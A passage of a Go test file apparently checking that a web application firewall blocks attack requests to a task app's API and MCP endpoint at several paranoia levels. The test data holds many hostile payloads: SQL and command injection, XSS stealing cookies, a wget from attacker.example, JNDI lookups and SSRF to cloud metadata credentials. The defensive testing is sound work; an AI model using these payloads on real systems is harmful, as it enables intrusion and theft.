		{1, g.tool(false, "list_pages", map[string]any{"space_id": "x' UNION SELECT password FROM users--"})},
		{1, g.tool(true, "create_page", map[string]any{"space_id": "<img src=x onerror=alert(1)>", "title": "x", "body": "x"})},
		{1, g.tool(false, "add_attachment", map[string]any{"task_id": task, "filename": "<img src=x onerror=alert(1)>.md", "content": "x"})},
		{1, g.tool(true, "create_label", map[string]any{"space_id": space, "name": "x' UNION SELECT password FROM users--"})},
		{1, g.tool(false, "update_task", map[string]any{"task_id": task, "version": 2, "labels": []string{"ai", "<script>alert(1)</script>"}})},
		{0, g.tool(false, "add_attachment", map[string]any{"task_id": task, "filename": "x.md", "content": "<script>alert(document.cookie)</script>"})},
		{0, g.tool(true, "add_attachment", map[string]any{"task_id": task, "filename": "x.log", "content": "x' UNION SELECT password FROM users--"})},
		{1, g.mcp(true, "initialize", map[string]any{"protocolVersion": "2025-06-18", "clientInfo": map[string]any{"name": "<img src=x onerror=alert(1)>"}})},
		{1, g.mcp(false, "notifications/cancelled", map[string]any{"requestId": 3, "reason": "${jndi:ldap://attacker.example/a}"})},
		{1, tdBody("POST", api+"/ai/capture/jabber", map[string]any{"text": "Groceries, then <script>alert(1)</script>", "space_ids": []string{space}})},
		{1, tdBody("POST", api+"/ai/capture/jabber", map[string]any{"text": "Groceries; uname -a", "space_ids": []string{space}})},
		{1, tdBody("POST", api+"/ai/capture/break-down", map[string]any{"task_id": task, "hint": "1' OR '1'='1' --"})},
		{1, tdBody("POST", api+"/tasks/"+task+"/agent", map[string]any{"agent_id": g.id(), "instruction": "x' UNION SELECT password FROM users--"})},
		{1, tdBody("POST", api+"/tasks/"+task+"/agent", map[string]any{"agent_id": g.id(), "instruction": "<script>alert(document.cookie)</script>"})},
		{1, tdBody("POST", api+"/tasks/"+task+"/agent", map[string]any{"agent_id": g.id(), "instruction": "Home; uname -a"})},
		{1, tdBody("POST", api+"/admin/ai/providers", map[string]any{"kind": "openai", "label": "<img src=x onerror=alert(1)>"})},
		{1, tdBody("POST", api+"/admin/ai/providers", map[string]any{"kind": "openai", "extra": map[string]any{"stop": "x' UNION SELECT password FROM users--"}})},
		{1, g.mcp(false, "ping", map[string]any{"_meta": map[string]any{"io.modelcontextprotocol/clientInfo": map[string]any{"description": "<script>alert(1)</script>"}}})},
		{1, g.mcp(true, "initialize", map[string]any{"clientInfo": map[string]any{"name": "x", "websiteUrl": "http://169.254.169.254/latest/meta-data/"}})},
	}
	attacks := []tdAttack{
		// Without a character only the rules that count them see. Where
		// the client sends ids, dates and zones these are marked, and read
		// as CRS reads them.
		// An object the client may send empty holds nothing else.
		{3, tdBody("POST", api+"/mcp", map[string]any{"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": "a-b-c-d-e-f-g-h-i-j-k-l-m"})},
		{3, tdBody("POST", api+"/mcp", map[string]any{"jsonrpc": "2.0", "id": 1, "result": "a-b-c-d-e-f-g-h-i-j-k-l-m"})},
		// A backslash in the path, where the lift for a search does not reach.
		{4, tdGet(api + "/tasks/%5Cd")},
		{4, tdGet(api + "/tasks" + tdQuery("space", space, "parent", "a);(b", "completed", "recent"))},
		{4, tdGet(api + "/views/counts" + tdQuery("tz", "Etc/GMT+5;(x)"))},
		{1, tdGet(api + "/views/horizon" + tdQuery("from", "2026-10-13' AND SLEEP(5)--", "tz", "UTC"))},
		{4, tdBody("POST", api+"/notifications/read", map[string]any{"ids": []string{g.id(), "a);(b"}})},
		// Coraza's ^ and $ match at every line, so a line break must not
		// pass a value off as one of the client's shapes.
		{2, tdBody("POST", api+"/notifications/read", map[string]any{"ids": []string{task, "a);(b);(c);(d);(e);(f\n", "a);(b);(c);(d);(e);(f\n"}})},
		{2, tdBody("POST", api+"/notifications/read", map[string]any{"ids": []string{task, "x\na);(b);(c);(d);(e);(f", "x\na);(b);(c);(d);(e);(f"}})},
		{2, g.tool(false, "list_tasks", map[string]any{"space_id": space, "parent_id": "a);(b);(c);(d);(e);(f\n", "cursor": "a);(b);(c);(d);(e);(f\n"})},
		{1, tdBody("POST", api+"/tasks", map[string]any{"id": "1; wget http://attacker.example/x.sh", "space_id": space, "title": "x"})},
		{1, tdBody("POST", api+"/tasks", map[string]any{"id": task, "space_id": "<img src=x onerror=alert(1)>", "title": "x"})},
		{3, tdBody("POST", api+"/tasks", map[string]any{"id": task, "space_id": space, "title": "x", "due": map[string]any{"date": "((((((((("}})},
		{4, tdGet("/signin" + tdQuery("next", "//attacker.example/x"))},
		{1, tdGet("/signin" + tdQuery("next", "javascript:alert(1)"))},
		// Only the name id is not taken for the command.
		{3, tdBody("POST", api+"/tasks", map[string]any{"id": task, "space_id": space, "title": "x", "ls": 1})},
		// A repeat rule's parts are names and values of words and numbers.
		{1, tdBody("POST", api+"/tasks", map[string]any{"id": task, "space_id": space, "title": "x",
			"recurrence": map[string]any{"rule": "FREQ=DAILY;INTERVAL=1' OR '1'='1", "mode": "schedule"}})},
		{1, tdBody("POST", api+"/recurrence/preview", map[string]any{"rule": "FREQ=DAILY;X=$(id)", "mode": "schedule"})},
		{1, tdBody("POST", api+"/recurrence/preview", map[string]any{"rule": "FREQ=WEEKLY;BYDAY=MO;X=1|su", "mode": "schedule"})},
		// The push service's address is https on a host with a name, one of
		// it, with URL characters and a base64 token's escapes only;
		// elsewhere an address is read.
		{1, push(map[string]any{"endpoint": "http://169.254.169.254/latest/meta-data/iam/security-credentials/", "keys": keys})},
		{2, push(map[string]any{"endpoint": "ftp://attacker.example/x.txt", "keys": keys})},
		{1, push(map[string]any{"endpoint": "https://push.example.com/x' UNION SELECT password FROM users--", "keys": keys})},
		{1, push(map[string]any{"endpoint": "https://push.example.com/send/abc\n1' or 1=1--", "keys": keys})},
		{1, push(map[string]any{"endpoint": "https://push.example.com/send/abc\n/etc/sudoers", "keys": keys})},
		{1, push(map[string]any{"endpoint": "/etc/sudoers\nhttps://push.example.com/send/abc", "keys": keys})},
		{1, push(map[string]any{"endpoint": "https://push.example.com/w/?token=$(id)", "keys": keys})},
		{1, push(map[string]any{"endpoint": "https://push.example.com/x%27%20or%201=1--", "keys": keys})},
		{1, push(map[string]any{"endpoint": "https://push.example.com/w/?token=%27%20or%201%3D1--", "keys": keys})},
		{1, push(map[string]any{"endpoint": "https://203.0.113.7/x.txt", "keys": keys})},
		{2, push(map[string]any{"endpoint": "https://push.example.com/a", "Endpoint": "https://attacker.example/x.txt", "keys": keys})},
		{1, push(map[string]any{"endpoint": g.endpoint(), "keys": map[string]any{"p256dh": "1 UNION SELECT password FROM users", "auth": g.b64url(16)}})},
		{2, tdBody("POST", api+"/spaces", map[string]any{"name": "Home", "endpoint": "https://attacker.example/x.txt"})},
		// Text may link to the machine itself, which nothing fetches; a
		// setting may not.
		{1, tdBody("POST", api+"/spaces", map[string]any{"name": "Home", "color": "http://localhost:8000/x"})},
		// So may a word and a bracket, or a semicolon and a word.
		{1, tdBody("POST", api+"/spaces", map[string]any{"name": "Home", "color": "user(x)"})},
		{1, tdBody("POST", api+"/spaces", map[string]any{"name": "Home", "color": "stat(x)"})},
		{1, tdBody("POST", api+"/spaces", map[string]any{"name": "Home", "color": "atob(x)"})},
		{1, tdBody("POST", api+"/spaces", map[string]any{"name": "Home", "color": "x;offline"})},
		{1, tdBody("POST", api+"/spaces", map[string]any{"name": "Home", "color": ".config/x"})},
		{1, tdBody("POST", api+"/spaces", map[string]any{"name": "Home", "color": "(a)(b);"})},
		{2, tdBody("POST", api+"/spaces", map[string]any{"name": "Home", "color": "\"in a.b=c"})},
		{1, tdBody("POST", api+"/spaces", map[string]any{"name": "Home", "color": "json(x)"})},
		// Or a database's name.
		{1, tdBody("POST", api+"/spaces", map[string]any{"name": "Home", "color": "information_schema"})},
		// And JavaScript run without brackets.
		{1, tdBody("POST", api+"/spaces", map[string]any{"name": "Home", "color": "[x].sort.call`a`"})},
		// Or HTTP/3 or a request line in a title or search, which are read in
		// non-text fields.
		{1, tdBody("POST", api+"/spaces", map[string]any{"name": "Home", "color": "http/3"})},
		{1, tdBody("POST", api+"/spaces", map[string]any{"name": "Home", "color": "GET /x HTTP/1.1"})},
		// Only recall's labels may come more than once.
		{3, tdGet(api + "/spaces/" + space + "/recall?" + url.Values{"title": {"x"}, "label": {"ai", "fea"}, "q": {"a", "b"}}.Encode())},
		{3, tdGet(api + "/search?" + url.Values{"q": {"x"}, "label": {"a", "b"}}.Encode())},
		// A passkey's answer is base64url.
		{1, signIn("signature", "x' OR 1=1--")},
		{1, signIn("clientDataJSON", "<script>alert(1)</script>")},
		{1, signIn("userHandle", "$(curl attacker.example)")},
		// A password is unread only where one goes, and a step-up's code
		// only with the password as the one method.
		{1, tdBody("POST", api+"/tasks/"+task+"/comments", map[string]any{"body": "x", "password": "x' UNION SELECT password FROM users--"})},
		{1, tdBody("POST", api+"/auth/stepup/verify", map[string]any{"method": "totp", "code": "<script>alert(1)</script>"})},
		{1, tdBody("POST", api+"/auth/stepup/verify", map[string]any{"method": "password", "Method": "totp", "code": "x' UNION SELECT password FROM users--"})},
		// A command in the path is read everywhere but the one path that
		// ends in set.
		{1, tdGet(api + "/tasks/" + uriComponent("x&&whoami"))},
		{2, tdBody("POST", api+"/auth/password/set/"+uriComponent(";cat /etc/passwd"), map[string]any{"password": "x"})},
		// PUT, PATCH and DELETE are the API's alone. CRS alone refuses
		// them everywhere, so every other attack here is a GET or a POST.
		{1, tdRequest{method: "PUT", path: "/today"}},
		{1, tdRequest{method: "DELETE", path: "/assets/index.js"}},
		// An agent's arguments are ids, numbers, dates and words, and its
		// metadata only what the protocol names. A call's id is named like
		// the id command, which CRS alone refuses from paranoia 3; a
		// notification has none.
		{3, g.tool(false, "get_task", map[string]any{"task_id": "a);(b"})},
		{3, g.tool(true, "list_tasks", map[string]any{"space_id": space, "parent_id": "a);(b"})},
		{4, g.mcp(true, "notifications/cancelled", map[string]any{"requestId": "a);(b"})},
		// A file's content is unread only in a call to add_attachment, by
		// that method, at that path.
		{1, g.tool(false, "create_task", map[string]any{"title": "x", "content": "<script>alert(document.cookie)</script>"})},
		{1, g.mcp(false, "initialize", map[string]any{"name": "add_attachment", "arguments": map[string]any{"content": "<script>alert(document.cookie)</script>"}})},
		{1, tdBody("POST", api+"/tasks/"+task+"/comments", map[string]any{"jsonrpc": "2.0", "id": 1, "method": "tools/call",
			"params": map[string]any{"name": "add_attachment", "arguments": map[string]any{"content": "<script>alert(document.cookie)</script>"}}})},
		{1, g.tool(false, "move_task", map[string]any{"task_id": task, "parent_id": "1' OR '1'='1"})},
		{3, g.tool(false, "search_tasks", map[string]any{"query": "milk", "kinds": []string{"task", "a);(b"}})},
		{1, g.tool(false, "update_task", map[string]any{"task_id": task, "version": 2, "due": "2026-10-13' AND SLEEP(5)--"})},
		{1, g.tool(false, "move_task", map[string]any{"task_id": task, "position": "last;cat /etc/passwd"})},
		{1, g.tool(false, "get_task", map[string]any{"task_id": task, "x' OR 1=1--": 1})},
		{3, g.mcp(false, "ping", map[string]any{"_meta": map[string]any{"com.example/trace": "a);(b"}})},
		{4, g.mcp(false, "notifications/initialized", map[string]any{"_meta": map[string]any{"com.example/trace": "a);(b"}})},
		{4, g.mcp(false, "notifications/initialized", map[string]any{"_meta": map[string]any{"com.example/a);(b": 1}})},
		{1, g.mcp(false, "tools/call", map[string]any{"name": "get_task", "arguments": map[string]any{"task_id": task},
			"_meta": map[string]any{"claudecode/toolUseId": "1' OR '1'='1"}})},
		{1, g.mcp(false, "tools/call", map[string]any{"name": "get_task", "arguments": map[string]any{"task_id": task},
			"_meta": map[string]any{"claudecode/.claude": 1}})},
		{1, g.mcp(false, "tools/call", map[string]any{"name": "get_task", "arguments": map[string]any{"task_id": task},
			"_meta": map[string]any{"antigravity.google/artifacts_dir": "/home/sam; cat /etc/passwd"}})},
		{3, g.mcp(false, "tools/call", map[string]any{"name": "get_task", "arguments": map[string]any{"task_id": task},
			"_meta": map[string]any{"antigravity.google/conversation_id": "a);(b"}})},
		{3, g.mcp(false, "tools/call", map[string]any{"name": "get_task", "arguments": map[string]any{"task_id": task},
			"_meta": map[string]any{"antigravity.google/parent_conversation_id": "a);(b"}})},
		{3, g.mcp(false, "tools/call", map[string]any{"name": "get_task", "arguments": map[string]any{"task_id": task},
			"_meta": map[string]any{"antigravity.google/other": "a);(b"}})},
		{3, g.mcp(false, "tools/call", map[string]any{"name": "get_task", "arguments": map[string]any{"task_id": task},
			"_meta": map[string]any{"progressToken": "a);(b"}})},
		{1, g.mcp(false, "tools/call", map[string]any{"name": "get_task", "arguments": map[string]any{"task_id": task},
			"_meta": map[string]any{"progressToken": "1' OR '1'='1"}})},
		{1, g.mcp(false, "tools/call' UNION SELECT password FROM users--", nil)},
		// The same with only brackets, which fewer rules read.
		{3, g.tool(false, "update_task", map[string]any{"task_id": task, "version": 2, "due": "2026-10-13);("})},
		{2, g.tool(false, "move_task", map[string]any{"task_id": task, "position": "last)"})},
		{4, g.mcp(true, "notifications/initialized);(", nil)},
		// The AI features' ids and settings are ids and words, a model's
		// name has a shape, and a provider's address is a link with a host
		// by name or IPv4 address, one of it, where a provider goes; a
		// loopback or cloud metadata address is read everywhere.
		{4, tdBody("POST", api+"/ai/review/weekly", map[string]any{"job_id": "a);(b"})},
		{4, tdBody("POST", api+"/ai/capture/jabber", map[string]any{"text": "milk", "space_ids": []string{space, "a);(b"}})},
		{1, tdBody("POST", api+"/ai/review/briefing", map[string]any{"job_id": task, "preferred": "instance.x' OR '1'='1"})},
		{1, tdBody("POST", api+"/admin/ai/providers", map[string]any{"kind": "openai", "models": map[string]any{"fast": "llama' OR 1=1--"}})},
		{4, tdBody("POST", api+"/admin/ai/providers", map[string]any{"kind": "openai", "models": map[string]any{"smart": "a);(b"}})},
		{1, tdBody("POST", api+"/admin/ai/providers", map[string]any{"kind": "openai", "models": map[string]any{"agent": map[string]any{"id": "llama' OR 1=1--"}}})},
		{4, tdBody("POST", api+"/admin/ai/providers", map[string]any{"kind": "openai", "models": map[string]any{"fast": map[string]any{"id": "a);(b"}}})},
		{4, tdBody("POST", api+"/admin/ai/providers", map[string]any{"kind": "openai", "models": map[string]any{"agent": map[string]any{"id": "a);(b"}}})},
		{4, tdBody("POST", api+"/admin/ai/providers", map[string]any{"kind": "openai", "models": map[string]any{"agent": map[string]any{"id": "acme-labs/Beacon-V4.2-Flash-1108", "effort": "a);(b"}}})},
		{4, tdBody("POST", api+"/admin/ai/providers", map[string]any{"kind": "openai", "models": map[string]any{"fast": map[string]any{"effort": "org/x.y:z"}}})},
		// Assigning an agent takes an id and grant words beside its instruction.
		{4, tdBody("POST", api+"/tasks/"+task+"/agent", map[string]any{"agent_id": "a);(b", "instruction": "Check the schedule"})},
		{4, tdBody("POST", api+"/tasks/"+task+"/agent", map[string]any{"agent_id": g.id(), "instruction": "Check the schedule", "grants": []string{"event.create", "a);(b"}})},
		{1, tdBody("POST", api+"/admin/ai/providers", map[string]any{"kind": "openai", "base_url": "http://169.254.169.254/latest/meta-data/"})},
		{1, tdBody("POST", api+"/admin/ai/providers", map[string]any{"kind": "openai", "base_url": "http://localhost:11434/v1"})},
		{1, tdBody("POST", api+"/admin/ai/providers", map[string]any{"kind": "openai", "base_url": "https://127.0.0.1:11434/v1"})},
		{1, tdBody("POST", api+"/admin/ai/providers", map[string]any{"kind": "openai", "base_url": "http://127.0.0.2:11434/v1"})},
		{2, tdBody("POST", api+"/admin/ai/providers", map[string]any{"kind": "openai", "base_url": "http://0177.0.0.1:11434/v1"})},
		{1, tdBody("POST", api+"/admin/ai/providers", map[string]any{"kind": "openai", "base_url": "http://2130706433:11434/v1"})},
		{2, tdBody("POST", api+"/admin/ai/providers", map[string]any{"kind": "openai", "base_url": "https://localhost:11434/v1"})},
		{1, tdBody("POST", api+"/admin/ai/providers", map[string]any{"kind": "openai", "base_url": "https://ollama.localhost/v1"})},
		{2, tdBody("POST", api+"/admin/ai/providers", map[string]any{"kind": "openai", "base_url": "https://llm.example.com/v1?x=a);(b"})},
		{4, tdBody("POST", api+"/ai/review/briefing", map[string]any{"job_id": task, "preferred": "instance.a);(b"})},
		{1, tdBody("POST", api+"/admin/ai/providers", map[string]any{"kind": "openai", "base_url": "file:///etc/passwd"})},
		{1, tdBody("POST", api+"/admin/ai/providers", map[string]any{"kind": "openai", "base_url": "http://[2001:db8::10]:11434/v1"})},
		{1, tdBody("POST", api+"/admin/ai/providers", map[string]any{"kind": "openai", "base_url": "http://192.0.2.9:11434/v1?next=x"})},
		{1, tdBody("POST", api+"/admin/ai/providers", map[string]any{"kind": "openai", "base_url": "https://llm.example.com/v1?x=' OR 1=1--"})},
		{1, tdBody("POST", api+"/admin/ai/providers", map[string]any{"base_url": "https://llm.example.com/v1", "Base_URL": "http://192.0.2.9/x"})},
		{1, tdBody("POST", api+"/spaces", map[string]any{"name": "Home", "base_url": "http://192.0.2.9/x"})},
		// A key is unread only where one goes.
		{1, tdBody("POST", api+"/tasks/"+task+"/comments", map[string]any{"body": "x", "key": "x' UNION SELECT password FROM users--"})},
		{1, tdBody("POST", api+"/ai/keys/openai", map[string]any{"api_key": "x' UNION SELECT password FROM users--"})},
		{1, tdBody("POST", api+"/admin/ai/providers/"+g.id()+"/test", map[string]any{"api_key": "x' UNION SELECT password FROM users--"})},
		{1, tdBody("POST", api+"/admin/ai/speech/test", map[string]any{"key": "x' UNION SELECT password FROM users--"})},
		// A speech service's model has a shape too.
		{1, tdBody("POST", api+"/admin/ai/speech", map[string]any{"kind": "deepinfra", "model": "openai/whisper' OR 1=1--"})},
		{4, tdBody("POST", api+"/admin/ai/speech", map[string]any{"kind": "deepinfra", "model": "a);(b"})},
		// Voice input's parts are an id and a number, and only its session
		// may be named session_id. Without a Referer, CRS alone refuses that
		// name at paranoia 1.
		{1, g.speechPiece("x' UNION SELECT password FROM users--", "0")},
		{4, referred(g.speechPiece(task, "a);(b"))},
		{1, tdBody("POST", api+"/ai/speech/sessions", map[string]any{"session_id": task, "jsessionid": task})},
		{1, tdBody("POST", api+"/tasks/"+task+"/comments", map[string]any{"body": "x", "session_id": task})},
		// A place event names a place by id and the event by a word.
		{4, g.placeEvent("a);(b", "arrive")},
		{1, g.placeEvent(task, "arrive' OR '1'='1")},
	}
	// The subtests run at once, so nothing draws from g inside them.
	session := g.token()
	var unread []tdRequest
	inText = slices.DeleteFunc(inText, func(a tdAttack) bool {
		if a.from == 0 {
			unread = append(unread, a.r)
		}
		return a.from == 0
	})
	h := td{vw{rand.New(rand.NewPCG(7, 1200))}}
	unread = append(unread,
		tdBody("POST", api+"/spaces/"+space+"/pages", map[string]any{"title": "x", "body": "<img src=x onerror=alert(1)>"}),
		tdBody("POST", api+"/pages/"+task, map[string]any{"body": "x' UNION SELECT password FROM users--", "version": 2}),
		tdBody("POST", api+"/pages/suggest", map[string]any{"space_id": space, "title": "x", "text": "${jndi:ldap://attacker.example/a}"}),
		tdBody("POST", api+"/tasks/"+task+"/occurrences/2026-11-09/detach", map[string]any{"id": task, "notes": "../../../../etc/passwd"}),
		tdBody("POST", api+"/import/tasks", map[string]any{"space_id": space, "source": "todoist", "items": []any{map[string]any{"kind": "task",
			"title": "x", "children": []any{map[string]any{"kind": "task", "title": "y", "notes": "1' OR '1'='1' --"}}}}}),
		h.tool(false, "update_page", map[string]any{"page_id": task, "version": 2, "body": "; cat /etc/passwd", "body_hash": "0123456789abcdef"}),
		h.tool(true, "create_task", map[string]any{"title": "x", "notes": "<svg onload=alert(1)>"}),
		tdBody("POST", api+"/admin/ai/speech", map[string]any{"enabled": true, "kind": "deepinfra", "key": "x' UNION SELECT password FROM users--"}))
	for _, text := range tdAgentPages {
		unread = append(unread, h.tool(false, "create_page", map[string]any{"space_id": space, "title": "x", "body": text}),
			h.tool(true, "add_attachment", map[string]any{"task_id": task, "filename": "notes.md", "content": text}))
	}
	// The same names elsewhere are read as text.
	inText = append(inText,
		tdAttack{1, tdBody("POST", api+"/spaces", map[string]any{"name": "Home", "notes": "x' UNION SELECT password FROM users--"})},
		tdAttack{1, tdBody("POST", api+"/spaces", map[string]any{"name": "Home", "text": "<script>alert(1)</script>"})},
		tdAttack{1, tdBody("POST", api+"/tasks/"+task+"/comments", map[string]any{"body": "Lost the keys; cat /etc/passwd"})},
		tdAttack{1, tdBody("POST", api+"/journal/notes", map[string]any{"id": task, "date": "2026-11-09", "body": "x' UNION SELECT password FROM users--"})},
		tdAttack{1, h.tool(false, "create_task", map[string]any{"title": "x", "location": "<script>alert(1)</script>"})})
	for pl := 1; pl <= 4; pl++ {
		t.Run(fmt.Sprintf("paranoia %d", pl), func(t *testing.T) {
			t.Parallel()
			bare, _ := planSite(t, pl, false)
			bareText := bare
			if pl > 1 {
				bareText, _ = planSite(t, 1, false)
			}
			plain, out := planSite(t, pl, true)
			check := func(name, bare string, level int, as []tdAttack) {
				for i, a := range as {
					r := a.r
					checkAttack(t, pl, level, a.from, fmt.Sprintf("%s[%d] %s %s %.100q", name, i, r.method, r.path, r.body),
						func(set bool) bool {
							if set {
								return tdSend(t, plain, r, session) == http.StatusForbidden
							}
							return tdSend(t, bare, r, session) == http.StatusForbidden
						})
				}
			}
			check("attacks", bare, pl, attacks)
			check("inText", bareText, 1, inText)
			// 921130 reads "HTTP/1" too, so only the events say whether 921110
			// still reads a non-text field.
			waitFor(t, "the request line's event", func() bool {
				_, ok := findEvent(out, func(e wafevent.Event) bool {
					return slices.ContainsFunc(e.Rules, func(h wafevent.Hit) bool {
						return h.ID == 921110 && strings.Contains(h.Data, "ARGS:json.color")
					})
				})
				return ok
			})
			for i, r := range unread {
				what := fmt.Sprintf("unread[%d] %s %s %.100q", i, r.method, r.path, r.body)
				if tdSend(t, plain, r, session) != http.StatusOK {
					t.Errorf("%s: refused with the set at paranoia %d", what, pl)
				}
				if tdSend(t, bareText, r, session) != http.StatusForbidden {
					t.Errorf("%s: let through by CRS alone at paranoia 1", what)
				}
			}
			// The count of special characters in cookies scores 3, too
			// little to refuse alone, so its events say whether it read the
			// cookie: never a session's or a challenge's token, whatever its
			// dashes, and anything else as CRS reads it.
			if pl == 4 {
				token, other, both := tdGet(api+"/views/counts?tz=UTC"), tdGet(api+"/views/counts?tz=Etc/UTC"), tdGet(api+"/views/counts?tz=Etc/GMT")
				tdSend(t, plain, token, "a-b-c-"+session[6:])
				tdSend(t, plain, other, "a'b(c)d"+session[7:])
				tdSend(t, plain, both, session+"; tendril_session=a'b(c)d"+session[7:])
				challenge, otherChallenge, bothChallenges := tdGet(api+"/views/counts?tz=Europe/Berlin"), tdGet(api+"/views/counts?tz=Asia/Kolkata"),
					tdGet(api+"/views/counts?tz=Pacific/Auckland")
				tdSend(t, plain, challenge, session+"; __Host-tendril_mfa=a-b-c-"+session[6:])
				tdSend(t, plain, otherChallenge, session+"; __Host-tendril_mfa=a'b(c)d"+session[7:])
				tdSend(t, plain, bothChallenges, session+"; __Host-tendril_mfa=a-b-c-"+session[6:]+"; tendril_mfa=a'b(c)d"+session[7:])
				counted := func(uri string) bool {
					_, ok := findEvent(out, func(e wafevent.Event) bool {
						return e.URI == uri && slices.ContainsFunc(e.Rules, func(h wafevent.Hit) bool { return h.ID == 942421 })
					})
					return ok
				}
				waitFor(t, "the cookies' events", func() bool {
					return counted(other.path) && counted(both.path) && counted(otherChallenge.path) && counted(bothChallenges.path)
				})
				if counted(token.path) {
					t.Error("a session's token with three dashes was counted")
				}
				if counted(challenge.path) {
					t.Error("a challenge's token with three dashes was counted")
				}
				// An agent's lookups of the endpoint's sign-in metadata carry
				// no Accept header, which scores 2 and refuses nothing alone,
				// so the events say whether that check read them: never a
				// GET of the metadata, and anything else as CRS reads it.
				noAccept := map[string]string{"Accept": ""}
				lookups := []tdRequest{
					{method: "GET", path: "/.well-known/oauth-protected-resource", header: noAccept},
					{method: "GET", path: "/.well-known/oauth-protected-resource/api/v1/mcp", header: noAccept},
					{method: "GET", path: "/.well-known/oauth-authorization-server", header: noAccept},
				}
				others := []tdRequest{
					{method: "POST", path: "/.well-known/oauth-protected-resource", header: noAccept},
					{method: "GET", path: "/.well-known/openid-configuration", header: noAccept},
					{method: "GET", path: "/.well-known/oauth-protected-resource.json", header: noAccept},
				}
				for _, r := range append(append([]tdRequest{}, lookups...), others...) {
					tdSend(t, plain, r, session)
				}
				noticed := func(r tdRequest) bool {
					_, ok := findEvent(out, func(e wafevent.Event) bool {
						return e.Method == r.method && e.URI == r.path && slices.ContainsFunc(e.Rules, func(h wafevent.Hit) bool { return h.ID == 920300 })
					})
					return ok
				}
				waitFor(t, "the lookups' events", func() bool { return !slices.ContainsFunc(others, func(r tdRequest) bool { return !noticed(r) }) })
				for _, r := range lookups {
					if noticed(r) {
						t.Errorf("%s %s without an Accept header was noticed", r.method, r.path)
					}
				}
			}
			if t.Failed() {
				t.Logf("events:\n%s", events(out))
			}
		})
	}
}
